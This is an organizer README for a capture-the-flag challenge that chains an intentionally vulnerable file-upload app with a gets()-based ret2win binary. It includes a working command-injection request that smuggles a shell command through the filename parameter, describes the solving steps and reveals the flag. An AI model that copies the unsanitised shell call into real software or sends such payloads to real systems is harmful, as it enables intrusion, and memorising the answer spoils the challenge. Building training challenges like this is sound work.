# the-vault — finale

Two chained bugs: an unrestricted file upload with a real RCE primitive
(web + gets-you-in), and a classic ret2win stack overflow (pwn — the
actual escalation). Fully solvable offline, no live infra required — the
GitHub-Actions-delivered SSH shell described in the architecture plan is
an *optional alternate* way to attempt the pwn step interactively, not a
requirement.

Now a SvelteKit + Tailwind app (see `../../DEPLOYMENT.md`). Its intro
screen is `BootTerminal` from `@techhunt/ui` — a real Svelte 5 port of
fightclub-akrist-main/FightClub.jsx's `Boot` component (same
line-by-line typed-log behavior, click-to-skip, and CSS/cursor-blink,
just with vault-flavored boot lines instead of Fight Club's).

## Running it

```bash
npm install   # from challenges/ root, first time
npm run build && node build/index.js
```

Run the built server from inside this directory (not elsewhere) — the
upload/preview routes resolve `uploads/` and `./vault` relative to
`process.cwd()`, same convention as netdiag's `flagctl`.

## Deployment note

Uses `@sveltejs/adapter-node`, not `adapter-vercel` — needs a real,
always-present filesystem for `uploads/` and needs to execute a bundled
ELF binary matching the deployment host's architecture, same reasoning
as netdiag and filedrop.

## The web bug: filename-driven command injection

`/upload` accepts any filename/content with zero validation — already a
real "unrestricted file upload" finding on its own. What makes it an RCE
primitive is `/preview?name=<x>`, which shells out to `file uploads/<x>`
with the attacker-controlled name concatenated directly into the
command string. You don't even need a prior matching upload — `/preview`
never checks the file exists before running the command:

```
$ curl -s -G http://localhost:3013/preview \
    --data-urlencode "name=notexist; cp ./vault uploads/vault-leaked; echo done"
uploads/notexist: cannot open `uploads/notexist' (No such file or directory)
done
$ curl -s -o vault-leaked http://localhost:3013/uploads/vault-leaked
$ chmod +x vault-leaked
```

## The pwn bug: ret2win

`vault.c`'s `intake()` reads into a 16-byte buffer with `gets()`, no
stack protector, no PIE. Chain the 13 hidden functions' addresses (each
`ret`s into the next) to spell `VAULTBREACHED`, one letter per function
— same technique already proven twice on this exact source lineage
(`techhunt_2025-main/buffer_overflow`, and this app's own prior
`docker/techhunt-shell/challenge/main.c`), but a fresh compile here so
neither prior public writeup's addresses transfer:

```
$ nm vault | grep -E " T (seal|crack|probe|force|strain|bend|wrench|ease|gap|cut|hinge|edge|door)$"
$ python3 solve.py ./vault-leaked
letters seen: VAULTBREACHED
OK — matches the expected sequence.
```

Flag: `flag{VAULTBREACHED}` (see the hub's `content.ts` for the exact
seeded value).

A reference solver is at `solve.py` for organizer verification — not
shipped to players.

## The optional live-SSH path (untested here)

`Dockerfile` and `.github/workflows/provision.yml` implement the
GH-Actions-dispatched, tmate-tunneled SSH delivery from the architecture
plan §4 — a separate GitHub repo dispatches a short-lived runner that
drops a player into a real shell with `vault` sitting in their home
directory, torn down automatically when the job times out. This is
**not required** to solve the challenge (the upload RCE already hands
over the binary) and **cannot be verified in this environment** — it
needs a real GitHub repo with Actions enabled, a `GITHUB_DISPATCH_TOKEN`,
a `TEAM_FLAG_SECRET`, and a published `ghcr.io` image before it can run
at all. Treat it as a documented design, not a tested one. If you build
the image from this directory, `Dockerfile`'s `COPY vault ...` line now
resolves correctly since the binary sits right next to it.

## TODO (organizer)

- [ ] Deploy the upload site to Render (or similar — see deployment note
      above), update `site_url` in the hub's `content.ts`
- [ ] Rebuild `vault` on/for the actual deployment host rather than
      copying the locally-compiled one, to be sure the architecture
      matches (same caveat as netdiag's `flagctl`)
- [ ] If you want the live-SSH path too: create the separate
      `techhunt2026-vault-runner` repo, build+push the `ghcr.io` image,
      wire `GITHUB_DISPATCH_TOKEN`/`TEAM_FLAG_SECRET`, and implement the
      hub-side `/api/challenges/verify-dispatch` and
      `/api/challenges/session-ready` endpoints this workflow calls
      (not built yet — see the architecture plan §4 for their contract)
- [ ] Sandbox the upload app before it goes live for real — it's a
      genuine RCE into a real shell, same caveat as netdiag
